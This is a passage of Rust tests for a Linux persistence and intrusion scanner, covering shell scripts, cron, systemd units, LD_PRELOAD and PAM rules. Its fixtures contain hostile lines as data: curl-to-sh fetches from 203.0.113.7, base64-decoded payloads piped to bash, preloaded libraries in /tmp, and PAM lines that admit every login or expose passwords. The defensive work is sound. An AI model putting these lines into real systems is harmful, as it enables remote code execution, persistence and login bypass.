            ("x=$(cat <<E)\nit's\nE\nX\necho 'x'", "bash"),
            ("x=$(cat <<E\nit's\nE\n)\nX\necho 'x'", "bash dash"),
            ("cat <<EOF >/dev/null\nEO\\\nF\nX\nEOF", "bash"),
            ("cat << {a,b} >/dev/null\n{a,b}\nX", "bash dash"),
            ("((1<<E))\nX\nE", "bash"),
            ("x=$[1<<E]\nX\nE]", "bash"),
            ("a[1<<E]=x\nX\nE]=x", "bash"),
            ("cat <<E >/dev/null\nX\nE", ""),
            ("echo $'\\'\nX\necho '\\'", "dash"),
            ("cat <<E\nE \nX\nE", ""),
            // what bash and dash take for two different things
            ("true &>/dev/null X", "dash"),
            ("true |& X", "bash"),
            ("cat <<<a; X", "bash"),
            ("cat <(X)", "bash"),
            ("cat < <(X)", "bash"),
            ("x=(a; X)", ""),
            ("x=(\nX\n)", ""),
            ("x=(\n$(X)\n)", "bash"),
            ("coproc X", "bash"),
            ("time X", "bash"),
            ("function f { X; }; f", "bash"),
            ("echo $'it\\'s'; X", "bash"),
            ("echo $'it\\'s' X \"'\"; X", "bash"),
        ] {
            let found = |first: &str| !signs_in_script("/opt/x", &format!("{first}\n{}\n", text.replace('X', "/dev/shm/x"))).is_empty();
            // `sh` can be either of them
            assert_eq!((found("#!/bin/bash"), found("#!/bin/sh")), (by.contains("bash"), !by.is_empty()), "{text:?}");
        }
    }

    /// cron starts the commands with the program that `SHELL` names.
    #[test]
    fn test_the_shell_of_cron() {
        let found =
            |text: &str| signs("/etc/cron.d/x", Area::Cron, text, &|_| true).into_iter().map(|s| (s.line, s.what)).collect::<Vec<_>>();
        assert_eq!(found("SHELL=/dev/shm/sh\n* * * * * root true\n"), [(1, STARTS_SHM)]);
        assert_eq!(found("SHELL = \"/etc/.x/sh\"\n* * * * * root true\n"), [(1, STARTS_HIDDEN)]);
        assert_eq!(found("SHELL=/bin/bash\nPATH=/tmp:/usr/bin\n* * * * * root true\n"), [(2, ODD_PROGRAM_FOLDER)]);
    }

    /// An account can write what it likes into its files: no text may take more time than its length asks for.
    #[test]
    fn test_long_texts_are_read_quickly() {
        let begun = std::time::Instant::now();
        let long = |piece: &str| piece.repeat((64 << 10) / piece.len());
        let pieces =
            ["true &&\n\n", "a |\n", "[", "a[0", "((", "$(", "`", "{ ", "f() ", "<<A\n", "a=(", "\"$(", "case x in ", "qx((;", "'\n"];
        for piece in pieces {
            let _ = signs("/home/lena/.bashrc", Area::Home, &long(piece), &|_| true);
            let _ = signs_in_script("/home/lena/x.sh", &long(piece));
        }
        // programs that start each other, and a long path in the place of each `{}`
        for piece in ["unshare ", "chroot / ", "nsenter -m ", "sudo -s ", "xargs ", "env -S "] {
            let _ = signs("/home/lena/.bashrc", Area::Home, &long(piece), &|_| true);
        }
        let many = format!("find /{} -exec {}\\;", "a".repeat(32 << 10), "{} ".repeat(10 << 10));
        let _ = signs("/home/lena/.bashrc", Area::Home, &many, &|_| true);
        // many short names in a folder with a long one
        let folder = format!("cd /{}\n", "a/".repeat(2_000));
        let _ = signs("/home/lena/.bashrc", Area::Home, &format!("{folder}{}", long("PATH=a:a:a:a:a:a\n")), &|_| true);
        // empty lines behind a `&&` do not end the command
        let text = format!("curl -s http://203.0.113.7/x |{}sh\n", "\n".repeat(100_000));
        assert_eq!(signs_in_script("/opt/x.sh", &text).iter().map(|s| s.what).collect::<Vec<_>>(), [FETCHES_NAMELESS]);
        // about 8 seconds, without the optimizations of a release: a busy laptop may need a few times as long
        assert!(begun.elapsed().as_secs() < 60, "{:?}", begun.elapsed());
        // one line with too much in it: sq says so, and has read the rest
        let deep = format!("echo {}x{}\n/dev/shm/x\n", "$(echo ".repeat(40), ")".repeat(40));
        let found = signs("/etc/profile.d/x.sh", Area::Login, &deep, &|_| true);
        assert!([TOO_DEEP, STARTS_SHM].iter().all(|what| found.iter().any(|s| s.what == *what)), "{found:?}");
    }

    /// The shell goes on in the next line for more reasons than a line can show.
    #[test]
    fn test_commands_over_several_lines() {
        let found = |text: &str| -> Vec<(String, String, &'static str)> {
            signs("/etc/profile.d/x.sh", Area::Login, text, &|_| true).iter().map(|s| (s.lines(), s.range(), s.what)).collect()
        };
        let one = |lines: &str, range: &str, what| vec![(lines.to_string(), range.to_string(), what)];
        let bad = "http://203.0.113.7/x";
        assert_eq!(found(&format!("true\ncurl -s {bad} |\n\n  sh\n")), one("line 2", "2p", FETCHES_NAMELESS));
        assert_eq!(found(&format!("true\nbash -c \"\ncurl -s {bad} \\\n| sh\n\"\n")), one("line 3", "3p", FETCHES_NAMELESS));
        assert_eq!(found(&format!("eval \"$(\ncurl -s {bad}\n)\"\n")), one("lines 1-3", "1,3p", FETCHES_NAMELESS));
        assert_eq!(found(&format!("{{\n  curl -s {bad}\n}} | sh\n")), one("lines 1-3", "1,3p", FETCHES_NAMELESS));
        assert_eq!(found(&format!("sh <<EOF\ncd /\ncurl -s {bad} | sh\nEOF\n")), one("line 3", "3p", FETCHES_NAMELESS));
        assert_eq!(found("python3 <<'EOF'\nimport os\nos.system('/dev/shm/x')\nEOF\n"), one("lines 1-4", "1,4p", STARTS_SHM));
        assert_eq!(found("cat <<EOF\nuse: python3 -c 'x'\nEOF\n"), []);
        // a quote that is never closed hides nothing
        assert_eq!(found(&format!("echo it's\ncurl -s {bad} | sh\n")), one("line 2", "2p", FETCHES_NAMELESS));
    }

    /// A library that no package brought, forced into programs.
    #[test]
    fn test_forced_libraries() {
        let found = |path: &str, area, text: &str| -> Vec<(Level, &'static str)> {
            signs(path, area, text, &|library| library != "/usr/local/lib/libsystem.so").into_iter().map(|s| (s.level, s.what)).collect()
        };
        let foreign = [(Level::Warn, LOADS_FOREIGN_LIBRARY)];
        assert_eq!(found("/etc/environment", Area::Login, "PATH=/usr/bin\nLD_PRELOAD=/usr/local/lib/libsystem.so\n"), foreign);
        assert_eq!(found("/etc/environment", Area::Login, "LD_PRELOAD=\"/usr/local/lib/libsystem.so\"\n"), foreign);
        assert_eq!(found("/home/lena/.bashrc", Area::Home, "export LD_AUDIT=/usr/local/lib/libsystem.so\n"), foreign);
        assert_eq!(found("/etc/cron.d/x", Area::Cron, "LD_PRELOAD=/usr/local/lib/libsystem.so\n* * * * * root true\n"), foreign);
        let unit = "/etc/systemd/system/x.service";
        for line in [
            "Environment=LD_PRELOAD=/usr/local/lib/libsystem.so",
            "Environment=\"A=b\" \"LD_PRELOAD=/usr/local/lib/libsystem.so\"",
            "Environment = 'LD_PRELOAD=/usr/lib/a.so:/usr/local/lib/libsystem.so'",
            "ExecStart=/usr/bin/env LD_PRELOAD=/usr/local/lib/libsystem.so /opt/x",
        ] {
            assert_eq!(found(unit, Area::Unit, &format!("[Service]\n{line}\n")), foreign, "{line}");
        }
        assert_eq!(found(unit, Area::Unit, "Environment=LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libjemalloc.so.2\n"), []);
        // their names, for the question who brought them
        let names = |text: &str| forced_libraries("/etc/profile.d/x.sh", Area::Login, text);
        assert_eq!(
            names("export LD_PRELOAD=libjemalloc.so.2:/opt/a.so\nLD_AUDIT='/opt/b.so' ls\n"),
            ["libjemalloc.so.2", "/opt/a.so", "/opt/b.so"]
        );
        assert_eq!(names("# LD_PRELOAD=/opt/a.so\necho LD_PRELOAD\n"), Vec::<String>::new());
        assert_eq!(names("LD_PRELOAD=/dev/shm/x.so ls\n"), Vec::<String>::new(), "that is a sign by itself");
    }

    #[test]
    fn test_login_rules() {
        let found = |text: &str| login_rules(text);
        for line in [
            "auth sufficient pam_permit.so",
            "auth\tSUFFICIENT\tpam_permit.so",
            "-auth [success=done default=ignore] pam_permit.so",
            "auth [success=2 default=ignore] pam_permit.so",
            "auth [ default=done ] /usr/lib/x86_64-linux-gnu/security/pam_permit.so",
            "auth \\\n sufficient pam_permit.so",
            "session optional pam_x.so |\nauth sufficient pam_permit.so",
        ] {
            assert_eq!(
                found(line).iter().map(|(_, level, what)| (*level, *what)).collect::<Vec<_>>(),
                [(Level::Fail, LETS_EVERYBODY_IN)],
                "{line}"
            );
        }
        // Debian and Ubuntu have these
        for line in [
            "auth required pam_permit.so",
            "session [default=1] pam_permit.so",
            "account sufficient pam_permit.so",
            "auth [success=1 default=ignore] pam_unix.so nullok",
            "auth optional pam_permit.so",
            "# auth sufficient pam_permit.so",
            "@include common-auth",
            "session optional pam_exec.so /usr/local/bin/tell",
        ] {
            assert_eq!(found(line), [], "{line}");
        }
        assert_eq!(found("auth optional pam_exec.so quiet expose_authtok /usr/local/bin/x"), [(1, Level::Warn, TELLS_PASSWORDS)]);
        assert_eq!(found("auth required /tmp/x.so"), [(1, Level::Fail, ODD_MODULE)]);
        assert_eq!(found("auth required pam_exec.so \\\n  /dev/shm/x"), [(1, Level::Fail, ODD_MODULE)]);
    }

    #[test]
    fn test_signs_in_files() {
        let short = |path: &str, area, text: &str| -> Vec<(usize, &'static str)> {
            signs(path, area, text, &|_| true).into_iter().map(|s| (s.line, s.what)).collect()
        };
        // a crontab: the time, and in the files of the system the account, stand in front of the command
        let cron = "MAILTO=root\n# comment\n*/5 * * * * root /tmp/x.sh\n@reboot nobody curl -s http://203.0.113.7/x | sh\n";
        assert_eq!(short("/etc/cron.d/x", Area::Cron, cron), [(3, STARTS_TEMP), (4, FETCHES_NAMELESS)]);
        assert_eq!(short("/var/spool/cron/crontabs/lena", Area::Cron, "0 3 * * * /dev/shm/x\n"), [(1, STARTS_SHM)]);
        // the library for all jobs below
        assert_eq!(short("/etc/crontab", Area::Cron, "LD_PRELOAD=/tmp/x.so\n17 * * * * root true\n"), [(1, LOADS_LIBRARY)]);
        // a script goes on in the folder where it went, and on the next line
        let script = "#!/bin/sh\ncd /tmp\n./x\ncurl -s https://example.com/x |\n  sh\n";
        assert_eq!(short("/etc/cron.daily/x", Area::Cron, script), [(3, STARTS_TEMP), (4, FETCHES)]);
        let unit = "[Service]\nEnvironment=LD_PRELOAD=/dev/shm/x.so\nExecStartPre=-/bin/mkdir -p /dev/shm/a\nExecStart=/bin/bash -c \\\n  'echo eA== | base64 -d | bash'\n";
        assert_eq!(short("/etc/systemd/system/x.service", Area::Unit, unit), [(2, LOADS_LIBRARY), (4, DECODES)]);
        assert_eq!(short("/etc/systemd/system/x.service", Area::Unit, "[Service]\nExecStart=@/tmp/.x/y y\n"), [(2, STARTS_HIDDEN)]);
        // a unit names the folder its commands start in; `cd` in one of them is over with it
        let unit = "[Service]\nWorkingDirectory=/tmp/.x\nExecStart=/bin/bash run.sh\n";
        assert_eq!(short("/etc/systemd/system/x.service", Area::Unit, unit), [(3, STARTS_HIDDEN)]);
        let unit = "[Service]\nWorkingDirectory=/opt/app\nExecStartPre=/bin/sh -c 'cd /tmp; touch x'\nExecStart=/bin/bash run.sh\n";
        assert_eq!(short("/etc/systemd/system/x.service", Area::Unit, unit), []);
        // loaded on one line, started on another
        let script = "#!/bin/sh\ncurl -so /opt/x http://203.0.113.7/x\nchmod +x /opt/x\n/opt/x\n";
        assert_eq!(short("/etc/cron.daily/x", Area::Cron, script), [(4, STARTS_NAMELESS)]);
        // other languages: only what is said in one line
        let python = "#!/usr/bin/env python3\nimport base64\ndata = base64.b64decode(x)\nexec(base64.b64decode(y))\n";
        assert_eq!(short("/etc/cron.daily/x", Area::Cron, python), [(4, DECODES)]);
        assert_eq!(short("/etc/cron.daily/x", Area::Cron, "#!/usr/bin/perl\nmy $x = decode_base64($y); # eval below\neval { a() };\n"), []);
        assert_eq!(short("/etc/cron.daily/x", Area::Cron, "\u{7f}ELF curl x | sh"), []);
        // login rules
        let pam = "auth sufficient pam_permit.so\nauth required pam_exec.so quiet /tmp/x.sh\nauth [success=1 default=ignore] pam_unix.so\n\
                   account sufficient pam_permit.so\nauth optional pam_permit.so\n";
        assert_eq!(short("/etc/pam.d/sshd", Area::Pam, pam), [(1, LETS_EVERYBODY_IN), (2, ODD_MODULE)]);
        // they are judged elsewhere
        assert_eq!(short("/etc/sudoers.d/x", Area::Sudo, "/tmp/x\n"), []);
        assert_eq!(short(PRELOAD, Area::Preload, "/tmp/x.so\n"), []);
    }
}
